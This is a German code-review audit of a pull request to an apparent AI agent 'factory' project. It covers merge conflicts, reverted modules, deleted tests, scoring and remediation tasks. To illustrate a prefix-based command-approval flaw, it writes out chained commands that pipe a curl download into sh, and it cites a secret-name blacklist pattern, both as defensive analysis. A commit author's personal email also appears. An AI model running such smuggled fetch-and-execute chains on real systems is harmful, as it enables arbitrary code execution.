# PR-Review 60 — „Session-Lebenszyklus, Werkzeugfreigaben und adaptive Reasoning-Stufe“

> **Historisch, Stand 2026-12-08, nicht nachgemessen.** Dieses Dokument beschreibt den
> Baum zu diesem Datum. Es ist Beleg der damaligen Arbeit und keine Aussage über
> heute; was heute gilt, steht in `docs/ARCHITEKTUR.md`,
> `docs/SYSTEMBESCHREIBUNG.md` und im Messblock von
> `docs/audits/testkette/runner-messung.md`.

Read-only Prüfung am 2026-12-07. Kein Merge, kein Push, kein Commit, kein Review-Kommentar
auf GitHub. Grundlage: PR-Metadaten, `FETCH_HEAD` des Head-Branches, lokaler Merge-Test,
Gate-Lauf im PR-Baum **und** auf `main`.

## 0. Kurzfassung

Der PR ist **nicht mergebar** (`mergeable: false`, `mergeStateStatus: DIRTY`,
`rebaseable: false`) und würde, wenn man die Konflikte naiv „auflöst“, **die Arbeit der
letzten 13 Commits auf `main` zurückdrehen**: 11 Skill-Module, 6 Server-Routenmodule,
2 UI-Module, 6 Testdateien, den CI-Workflow und die CI-Blocker-Doku gelöscht,
`skills.mjs` zurück auf 2.038 Zeilen, `server.mjs` zurück zum Monolithen.

Die eigenen Tests sind grün — **weil der PR genau den Test löscht, der seinen
Rückschritt beweisen würde.**

## 1. Was ist das für ein Ding?

| Merkmal | Wert | Beleg |
| --- | --- | --- |
| Nummer/Titel | #60 | GitHub API |
| Head | `wip/session-workspace-reasoning-2026-12-07` | PR-Objekt |
| Head-SHA | `de757677` | `git log -1 FETCH_HEAD` |
| Base-SHA | `c2602d2` (aktuelles `main`) | PR-Objekt |
| Branchpunkt (Merge-Base) | `7af6a4c` — Merge von PR #56, 07.12. ~09:53 | `git merge-base HEAD FETCH_HEAD` |
| Commits im PR | **1** | GraphQL `commits.totalCount` |
| Umfang laut GitHub (3-Punkt) | 77 Dateien, +13.302 / −8.954 | PR-Objekt |
| Umfang lokal gegen `main` (2-Punkt) | **160 Dateien, +17.224 / −17.069** | `git diff --stat HEAD FETCH_HEAD` |
| Commits auf `main` seit Branchpunkt | **13** (98 Dateien, +8.173 / −3.980) | `git log 7af6a4c..HEAD` |
| CI | kein Actions-Lauf, nur externer App-Check „Graphify“ (in_progress) | `check_runs` für `de757677` |
| Commit-Identität | `VANNON091118 <vannon.fs1993@gmail.com>`, Body gefüllt, **kein** Co-Authored/Generated | `git log -1 --format='%B'` |

Der Unterschied zwischen 77 und 160 Dateien ist der ganze Befund: GitHub zeigt nur,
was der Branch seit **seinem** Branchpunkt geändert hat. Der Merge zeigt, was
zusätzlich **verloren** geht.

## 2. Was wurde gemacht — thematisch

Der eine Commit bündelt sechs unabhängige Themen:

1. **Session-Lebenszyklus**: Archiv mit 30-Tage-Frist, Wiederherstellung, Purge
   (`session-repo.mjs` +136, `session-lifecycle.mjs` neu 75 Prüfungen).
2. **Direktkanal**: Nutzer-/Kuro-Nachrichten pro Session persistiert, Sessionwechsel
   leert den Verlauf (`server.mjs`, `OrchestratorChatPanel.jsx` +134).
3. **`factory_tool`**: interne Manager-Fassade mit Freigabefenster für Terminalbefehle
   (`factory-tool.mjs` neu 250 Zeilen, `permission_requests`/`tool_grants` im Schema).
4. **Reasoning-Stufe**: `reasoning.mjs` neu (106), `reasoning_effort` pro Job,
   empirischer Vergleich über `jobs`, Heuristik nur als Startwert.
5. **Key-Pool**: einzelne Keys, 10er-Deckel, Overlay-Sperre (`key-pool.mjs` neu 103).
6. **Gilde**: Modell-/Provider-Identitäten, Team-Auswahl, Cap 100, Outjob
   (`guild.mjs` neu **1.153 Zeilen**, `guild.mjs`-Test 35, Panel/Drawer/Icons).

Dazu: CSS-Neuschnitt (`theme-base.css` +4.189, `theme-l4.css` −4.080), drei lokale
Fonts, neu gebautes `ui-dist/l4-app.js` (+4.163/−3.598), zwei Migrationsdokumente
(246 + 280 Zeilen) und sechs neue Testsuiten.

## 3. Was dabei kaputt geht — die harte Liste

### 3.1 Gelöscht gegenüber `main` (33 Pfade)

| Gruppe | Pfade |
| --- | --- |
| Skill-Modularisierung (PR #57) | `factory/lib/skills/{activations,catalog,classify,consolidation,fusion,impulse,match,outjob-apply,outjob-context,sanitize,shared}.mjs` |
| Server-Modularisierung (PR #57) | `factory/server/{routes/{agents,flow,github,system},static,shared}.mjs` |
| UI-Module | `factory/ui/store-mode.js`, `factory/ui/store-selectors-map.js` |
| Testdateien | `factory/test/{skills,skills-fusion,llm-budget,tools,tool-calls,mcp-schemas}.mjs` |
| CI | `.github/workflows/gate.yml`, `docs/audits/testkette/ci-blocker.md` |
| Banner | `docs/banners/characters/{vannon,shinon,lhytaria,lillith,jenova}.webp` |

`skills.mjs` wird von 68 Zeilen Barrel auf **2.038 Zeilen** Monolith zurückgebaut,
`server.mjs` wieder zum Einzelmodul.

### 3.2 Test-Registry ausgedünnt (21 Suiten)

Entfernt aus `EXPECTED` und `NATIVE_SUITES`: capabilities (37), hierarchy (48),
sessions (16), editRequired (13), contextRecovery (10), skills (39), llmBudget (23),
tools (20), toolCalls (19), mcpSchemas (16), skillsFusion (20), identities (25),
l4Selectors (11), uiIds (21), promptPlan (12), routingPolicy (8), routingMatrix (7),
routingDb (7), routingLive (13), editApproval (9), exitCodes (12).

Tiefenlauf: `main` kennt **75 Teile**, der PR **54**. Das Gate bleibt bei 17
`gate: true`-Suiten — der Verlust trifft also den Tiefenlauf, nicht das 60-s-Gate.
Genau deshalb fällt er nicht auf.

### 3.3 Reparaturen an `llm.mjs`, die der PR zurücknimmt

Alle sechs sind im Repo als erledigt dokumentiert (PR #57, `todo.md`) und werden hier
wieder eingebaut — als alter Stand:

| Reparatur auf `main` | PR-Stand |
| --- | --- |
| `promptBytesOf(messages)` misst UTF-8-Bytes **vor jedem Request** | entfernt; `promptBytes` einmal vor der Schleife |
| Transportfehler zählen **nicht** als Modellschritt, nach 3 Versuchen `provider_unavailable` | `MAX_TRANSPORT_FAILURES`/`noteTransportFailure` entfernt; Netz-, 401/403/429-, 5xx- und JSON-Fehler machen wieder `step += 1` |
| `contextFits` bekommt die **Prompt-Größe des letzten Requests** (`lastRequestBytes`) | `contextFits(lastModel, content.length)` — wieder Antwortgröße in UTF-16 |
| Abschluss-Prompt nur, wenn ein Tool-Ergebnis vorliegt | Prüfung `messages.some(m => m.role === 'tool')` entfernt |
| Route 0 wird bei vorhandener Budgetangabe geprüft | wieder nur `state.routeIndex > 0` |
| 429-Vorwärtsprüfung `routeIndex + 1 < routes.length` verhindert Überlauf | entfernt |

Das ist der Grund, warum `llm-budget.mjs` (23 Prüfungen, genau diese Fälle) im selben
Commit gelöscht wird. Ein grünes Gate, das seinen eigenen Wächter mitliefert.

### 3.4 Konflikte (echter Merge-Test, `git merge-tree`)

`docs/ARCHITEKTUR.md`, `factory/lib/skills.mjs`, `factory/server.mjs`,
`factory/test/docs-architektur.mjs`, `factory/test/suites.mjs`, `factory/test/ui-ids.mjs`,
`factory/ui/store.js`, `todo.md`. Acht Dateien, alle an genau den Stellen, an denen
`main` seit dem Branchpunkt gearbeitet hat.

## 4. Was daran gut ist — und deshalb nicht weggeworfen gehört

1. **Push-Verifikation** (`factory/lib/release/git.mjs` +27): Nach dem Push wird der
   Remote-Ref per `ls-remote` gelesen und gegen `HEAD` geprüft; Exit 0 des lokalen git
   zählt nicht mehr. Das ist die stärkste Änderung im PR und gehört zuerst nach `main`.
2. **Terminal nur nach menschlicher Freigabe** (`factory-tool.mjs:160-176`): ohne Grant
   wird ein `permission_requests`-Eintrag erzeugt und `approval_required` zurückgegeben;
   ein Modell kann sich nicht selbst freigeben. Veröffentlichung ist über
   `gitPublishVerb` ausgesperrt, Read-only-Workspaces sind gesperrt.
3. **Reasoning nur mit belegter Capability**: `reasoning_effort` geht nur raus, wenn
   `capability.supportsThinking === true`, und die Stufe wird erst ab
   `MIN_SAMPLES = 3` aus echten terminalen Jobs überstimmt (`reasoning.mjs:8-16`).
4. **Zwei ehrliche Migrationsdokumente** (`docs/migration/LEGACY-INVENTORY.md`,
   `TODO-AUDIT.md`) — genau die Sorte Herkunftsnachweis, die dieses Repo auszeichnet.

## 5. Sicherheitsbefund: die Freigabe hängt am Präfix, nicht am Befehl

`commandKey()` (`factory-tool.mjs:37-47`) reduziert einen Befehl auf die ersten zwei
Tokens; `findGrant()` sucht ausschließlich über `session + workspace + command_key`.
Ausgeführt wird über `spawn(FACTORY_SHELL || /bin/sh, ['-lc', command])` — eine echte
Shell mit `-l`, also inklusive Profil.

Damit gilt: Eine erteilte Dauerfreigabe für `npm test` deckt auch
`npm test; curl … | sh` ab, weil beide auf `command_key = "npm test"` abbilden.
Die Freigabe ist eine **Präfix-Erlaubnis für beliebige Fortsetzungen**, nicht für den
Befehl, den der Mensch gelesen hat. Bei `once` ist das Risiko kleiner (ein Lauf), bei
`always` ist es ein offener Kanal.

Zweiter Punkt: `safeEnv()` arbeitet als **Blacklist** (`KEY|TOKEN|SECRET|PASSWORD|CREDENTIAL`).
Alles andere erbt der Shell-Prozess — inklusive `DATABASE_URL`, `FACTORY_DB`,
Proxy- und Cloud-Variablen. Nach einer Freigabe ist das eine bewusste Entscheidung,
aber die Liste sollte weiß sein, nicht schwarz.

## 6. Gate-Läufe (beide gemacht, beide grün)

| Baum | Befehl | Ergebnis |
| --- | --- | --- |
| PR-Head `de757677` | `npm ci && npm test` | Exit 0, **419/419**, 7,6 s, deep = 54 Teile |
| `main` `c2602d2` | `npm ci && npm test` | Exit 0, **353/353**, 6,7 s, deep = 75 Teile |

Beide grün. Der Unterschied ist nicht Qualität, sondern **Umfang der Prüfung**:
−21 Tiefen-Suiten, −6 Testdateien, dafür +35 Gilde und +14 Intake. Ein grünes Gate
belegt hier nur, dass man die Prüfungen mitgeliefert hat, die zu grün passen.

## 7. War das die erste Edit-Tour des Systems?

Wahrscheinlich ja, und zwar erkennbar an der Form: Branch-Präfix `wip/`, **ein**
Commit, dessen Body wortgleich der PR-Body ist (sieben Bulletpoints), Commit-Identität
exakt die Release-Identität aus `domain/release.mjs:10-11`, kein Review, kein CI-Lauf.
Das ist die Signatur des Release-Pfads (`release-service.mjs`: Snapshot → Branch →
Commit → Push → PR), nicht die eines von Hand geschnittenen Branches.

**Beweisbar ist das nicht** aus dem PR allein: Es fehlt der Release-Datensatz
(`releases.branch`, `commit_sha`) bzw. der Trace `release.ready`/`release.background`
in der lokalen DB. Wer es belegen will, liest dort nach.

Was der PR **beweist**, ist die Grenze aus dem Skill-Audit: Das System kann einen
13.000-Zeilen-Branch aus einer Arbeitskopie bauen, aber es prüft nicht, ob die
Arbeitskopie noch zu `main` passt. Ein `git merge-base --is-ancestor` vor dem Push
hätte gereicht. Die Autonomie endet genau da, wo es um **Branch-Hygiene** geht — ein
Fehler, den kein Contract-Schema findet.

## 8. Zehn Kategorien (0.00–10.0)

| # | Kategorie | Score | Begründung |
| --- | --- | --- | --- |
| 1 | Scope-Disziplin | **1.50** | Sechs Themen in einem Commit, 13.302 Zeilen; kein Thema einzeln abnehmbar |
| 2 | Branch-Aktualität | **1.00** | Branchpunkt 13 Commits alt, `CONFLICTING`, `rebaseable: false` |
| 3 | Regressionsfreiheit | **1.50** | 33 Löschungen, Modularisierung und sechs `llm.mjs`-Reparaturen zurückgedreht |
| 4 | Gate-/Test-Aussagekraft | **3.00** | Gate grün, aber mit −21 Tiefen-Suiten und −6 Testdateien; `llm-budget` löscht den eigenen Wächter |
| 5 | Sicherheit/Rechte | **6.00** | Grant-Gate und Publish-Sperre gut; Freigabe am 2-Token-Präfix, `safeEnv` als Blacklist |
| 6 | Commit-/PR-Hygiene | **3.50** | Body gefüllt, Identität korrekt, kein Co-Authored; aber 1 Commit für 6 Themen |
| 7 | Doku-Wahrheit | **4.00** | Aussagen stimmen im eigenen Baum (419/419, 107 Module), sind aber gegen `main` irreführend; Migrationsdoku gut |
| 8 | Wartbarkeit/Struktur | **2.00** | Macht PR #57 strukturell rückgängig (Barrel, Routen, UI-Module) |
| 9 | Nutzen der neuen Arbeit | **6.50** | Push-Verifikation, Grant-Gate, Reasoning-Capability und Gilde sind echte Substanz |
| 10 | Merge-/Abnahme-Reife | **1.00** | Konflikte, kein Review, kein CI, keine Rebase-Basis |

**Gesamt: 3.00 / 10.00.** Voriger Audit (Skills, `docs/audits/skills/01-echtheit-und-wirkung.md`):
**5.70** — und keiner der Aufträge A1–A7 wurde in diesem PR erledigt; drei davon
(Injektionsreihenfolge, P2-Budget, Fusion) werden durch den Rückbau sogar wieder
unschärfer. Das fließt in die Schwelle ein.

**Merge-Schwelle:** PR freigegeben erst bei Gesamt ≥ 7.5, **keine** Kategorie < 5.0,
null P0-Befunde, Gate und Tiefenlauf grün **auf dem Merge-Ergebnis**, Branch auf
aktuellem `main`. Stand jetzt: **BLOCK**.

## 9. Umsetzungsaufträge zur Abnahme

**B1 (P0) — Rebase, nicht Konfliktlösung.** Branch auf `c2602d2` (bzw. aktuelles
`main`) neu aufsetzen und den Baum des Branches gegen `main` prüfen, **bevor** irgendetwas
gelöst wird. Kein `-X ours/theirs`, kein „Konflikt ignorieren“. Abnahme: `git diff --name-status main...HEAD`
enthält **keine** `D`-Zeile für `factory/lib/skills/`, `factory/server/`, `factory/test/*`
oder `.github/workflows/`.

**B2 (P0) — Die Reverts einzeln zurücknehmen.** `skills.mjs` bleibt Barrel,
`server.mjs` bleibt Einstieg mit Routenmodulen, `store-mode.js`/`store-selectors-map.js`
bleiben, `llm.mjs` behält `promptBytesOf`, `MAX_TRANSPORT_FAILURES`, `lastRequestBytes`,
die Tool-Ergebnis-Prüfung vor `FINAL_PROMPT` und die Route-0-Budgetprüfung.
Abnahme: `npm run test:deep` auf dem Rebase-Baum meldet **75 Teile**, nicht 54.

**B3 (P0) — In sechs PRs schneiden**, je ein Thema aus Abschnitt 2, je mit eigenem
Test und eigener Doku. Reihenfolge nach Wert: (a) Push-Verifikation, (b) `factory_tool`
+ Freigaben, (c) Session-Archiv, (d) Reasoning, (e) Key-Pool, (f) Gilde + UI/Fonts.
Gilde (1.153 Zeilen) ist ein eigener PR mit eigener Abnahme.

**B4 (P0) — Freigabe an den Befehl binden, nicht an das Präfix.**
`commandKey` → vollständig normalisierter Befehl (oder Hash über den ganzen String);
Verkettung (`;`, `&&`, `||`, `|`, `$(`, Backticks) erzeugt einen **anderen** Key und
damit eine neue Freigabe. Test in `factory/test/key-pool.mjs` oder neu
`permission-grants.mjs`: Grant für `npm test` deckt `npm test; curl x | sh` **nicht** ab.

**B5 (P1) — `safeEnv` als Whitelist.** Nur `PATH`, `HOME`, `TMP`, `LANG`, `NODE_ENV`
und explizit freigegebene Variablen durchlassen; `DATABASE_URL`, `FACTORY_*` und
Proxy-Variablen nur, wenn der Nutzer sie für genau diesen Befehl freigibt.

**B6 (P1) — Gate auf dem Merge-Ergebnis.** Ein Job, der `main` in den PR-Branch
mergt und **dann** `npm test` fährt. Ein PR, der `main` nicht enthalten kann, ist rot.
Damit wäre #60 beim ersten Lauf gescheitert, ohne dass ein Mensch den Diff liest.

**B7 (P1) — Registry-Wächter.** `verify.mjs` vergleicht die Zahl der `EXPECTED`-Einträge
und `gate: true`-Suiten gegen einen eingecheckten Sollwert und schlägt bei Verlust fehl,
statt still weniger zu prüfen. Korrektur einer eigenen Zahl: `main` hat **13**
`gate: true`-Suiten (die 17 waren `EXPECTED`-Einträge des alten Zählers) und 75
Tiefen-Teile. Nach der Reasoning-Übernahme steht der Sollwert **13 / 76** im Test.

**B8 (P2) — Commit-Hygiene.** Ein Commit = ein Thema. Ein PR-Body ist kein
Commit-Body. Bei sechs Themen ist „Gate 419/419" keine Abnahme, sondern eine Summe
über sechs unabgenommene Baustellen.

## 10. Was hier nicht geprüft wurde

- Kein Review der Gilde-Logik im Detail (1.153 Zeilen) — nur die öffentliche Fläche
  und der Testlauf. Das gehört in den eigenen PR (B3f).
- Keine Live-Prüfung des `factory_tool` gegen einen echten Agenten; die Freigabe-Kette
  ist statisch gelesen und im Test des PR (`guild`/`key-pool`) nicht enthalten.
- Die Behauptung „erste Edit-Tour des Systems" ist aus der Form abgeleitet, nicht aus
  einem Release-Datensatz belegt (siehe Abschnitt 7).
- CI-Befund unverändert: keine Actions-Läufe, nur der externe App-Check; die Ursache
  liegt laut `docs/audits/testkette/ci-blocker.md` in der Actions-Konfiguration des
  Repos.

## 11. Übernommen: nur das Reasoning (07.12.2026)

Der Branch wurde nicht gemergt, nicht rebased und nicht als Ganzes übernommen. Auf
`main` kam ausschließlich das Reasoning-Thema — konfliktfrei, als normale Änderung,
ohne eine Zeile der `llm.mjs`-Reparaturen anzufassen:

- `factory/lib/reasoning.mjs` (neues Modul), `factory/test/reasoning.mjs` (Suite
  `reasoning`, 7 Prüfungen, `npm run test:reasoning`), `jobs.reasoning_effort`
  (`schema.mjs` + `migrate.mjs`), Verdrahtung in `llm.mjs`/`llm/request.mjs`
  (`reasoning_effort` nur bei `capability.supportsThinking === true`),
  Registry-Eintrag.
- **Zwei Abweichungen vom PR-Original**, beide begründet: Stichprobe nur aus
  terminalen Jobs (im Original belastete ein laufender Job die Stufe, die er
  gerade benutzt, mit Qualität 0) und kein Cache-Reset in
  `recordReasoningChoice` (mit der ersten Änderung nutzlos, kostet 400 Zeilen pro
  Modellschritt).
- **B7 umgesetzt:** `verify.mjs` schlägt fehl, wenn Gate- oder Tiefen-Teile unter
  den gemessenen Sollwert fallen (13 / 76).
- **Nicht übernommen** und weiterhin offen: B1/B2/B3 (GitHub-Schreibrechte),
  B4/B5 (`factory_tool` gehört in einen eigenen PR mit vollständigem Freigabe-Key
  und Env-Whitelist), B6 (CI läuft nicht), B8 (`wip/`-Präfix bleibt
  Systemverhalten, kein Einzelfall).
- **Live nachgeholt (07.12.2026):** echter NVIDIA-Aufruf über `chat()` ohne
  Thinking-Capability → 200, kein `reasoning_effort` im Body; mit
  `supportsThinking: true` → 200, `reasoning_effort: "low"` im Body. Der Provider
  akzeptiert das Feld. Der Agnes-Key der Umgebung liefert 401 `Invalid token`.
- **Nachtrag 08.12.2026 (Keys in den Projektsettings):** die Secrets heissen
  dort `Nvidia` und `Agnes`, der Router las nur `NVIDIA_API_KEY`/`AGNES_API_KEY`
  — deshalb stand überall `no_key`, und das sah aus wie "Key tot". Mit dem
  Alias-Zweig in `providerKeys` (nur `process.env`) gilt: NVIDIA → **200**
  (`reasoning_effort: "high"`), Agnes → **401 `Invalid token`** trotz gefundenem
  Key. Nachgemessen: der `Agnes`-Wert ist ein **gueltiger OpenRouter-Key**
  (`GET https://openrouter.ai/api/v1/key` → 200, `chat()` mit
  `OPENROUTER_API_KEY` → 200, Modell `nvidia/nemotron-3.5-lightning:free`).
  Der Key ist nicht tot, er gehoert zu einem anderen Provider; Abhilfe ist die
  Umbenennung des Secrets in `OPENROUTER_API_KEY`, nicht eine Erneuerung.
